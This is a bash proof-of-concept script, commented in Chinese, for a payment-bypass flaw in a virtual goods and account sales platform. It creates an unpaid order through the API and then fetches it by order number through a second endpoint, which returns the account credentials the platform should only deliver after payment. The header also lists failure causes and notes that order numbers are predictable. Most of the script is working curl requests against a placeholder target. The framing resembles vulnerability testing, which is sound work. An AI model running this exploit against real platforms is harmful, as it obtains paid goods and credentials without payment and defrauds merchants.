#!/usr/bin/env bash
# =============================================================================
# 虚拟商品/账号销售平台：按订单号取单未做支付门禁 —— 未支付 pending 订单直出交付凭据
# -----------------------------------------------------------------------------
# 前置条件
#   1) 一个普通 customer 账号的 HS256 JWT（自注册即可），Authorization: Bearer <JWT>
#   2) 一个 delivery_type=automatic 且有可售库存的商品变体：
#      product_id / variant_id / parameter_id / option_id（商品详情接口或前端取）
#   3) 只用自己刚建的订单；两条取单路径都有 user_id 归属校验，越权一律 403
#
# 判据（三条同时成立才命中）
#   a) POST /api/orders 返回 status=pending、payment_id=null、unlocked=false
#   b) GET  /api/orders/{id}           同一订单 delivered_content=null（平台本意：未支付不发货）
#   c) GET  /api/orders/number/{no}    同一订单 delivered_content 非空，含账号/密码明文
#
# 常见失败原因
#   * 403 {"error":"Access denied"} -> JWT 不属于该订单的 user_id；这不是 IDOR，换回自己的单
#   * delivered_content 为 null/[]  -> 商品非 automatic，或下单时账号池已空；换有库存的变体
#   * 404                           -> 订单号必须带 ORD- 前缀且与订单号字段精确匹配
#   * 401                           -> JWT 过期（HS256，注意执行机时钟偏差）
#   * 订单号可预测：ORD-<建单 epoch 毫秒>，created_at 与数字段可互相推算
# =============================================================================
set -u
BASE="${BASE:-https://<target>}"
JWT="${JWT:?export JWT=<本人 customer JWT>}"
PRODUCT_ID="${PRODUCT_ID:-13}"
VARIANT_ID="${VARIANT_ID:-10}"
PARAM_ID="${PARAM_ID:-12}"
OPTION_ID="${OPTION_ID:-37}"

echo "== [1] 建单（零支付） =="
CREATE=$(curl -sk -X POST "$BASE/api/orders" \
  -H "Authorization: Bearer $JWT" -H 'Content-Type: application/json' \
  --data "{\"product_id\":${PRODUCT_ID},\"variant_id\":${VARIANT_ID},\"quantity\":1,\"parameter_options\":[{\"parameter_id\":${PARAM_ID},\"option_id\":${OPTION_ID}}]}")
echo "$CREATE"
ORDER_ID=$(printf '%s' "$CREATE" | python3 -c 'import sys,json;print(json.load(sys.stdin)["order"]["id"])')
ORDER_NO=$(printf '%s' "$CREATE" | python3 -c 'import sys,json;print(json.load(sys.stdin)["order"]["order_number"])')
echo "order_id=$ORDER_ID order_number=$ORDER_NO"

echo "== [2] 按 id 取单（正确路径：交付内容应为 null） =="
curl -sk "$BASE/api/orders/$ORDER_ID" -H "Authorization: Bearer $JWT" \
  | python3 -c 'import sys,json;o=json.load(sys.stdin).get("order",{});print({k:o.get(k) for k in ("id","status","payment_id","unlocked","delivered_content")})'

echo "== [3] 按订单号取单（缺陷路径：未支付也回交付内容） =="
curl -sk "$BASE/api/orders/number/$ORDER_NO" -H "Authorization: Bearer $JWT" \
  | python3 -c 'import sys,json
o=json.load(sys.stdin).get("order",{})
d=o.get("delivered_content")
print("status=%s unlocked=%s payment_id=%s delivered_len=%s" % (o.get("status"),o.get("unlocked"),o.get("payment_id"),0 if d is None else len(d)))
print(json.dumps(d,ensure_ascii=False)[:600] if d else "")'

echo "== [4] 归属对照（可选）：换另一个账号 JWT，两条路径都应 403 =="
# curl -sk -o /dev/null -w 'id-path=%{http_code}\n'     "$BASE/api/orders/$ORDER_ID"        -H "Authorization: Bearer $OTHER_JWT"
# curl -sk -o /dev/null -w 'number-path=%{http_code}\n' "$BASE/api/orders/number/$ORDER_NO" -H "Authorization: Bearer $OTHER_JWT"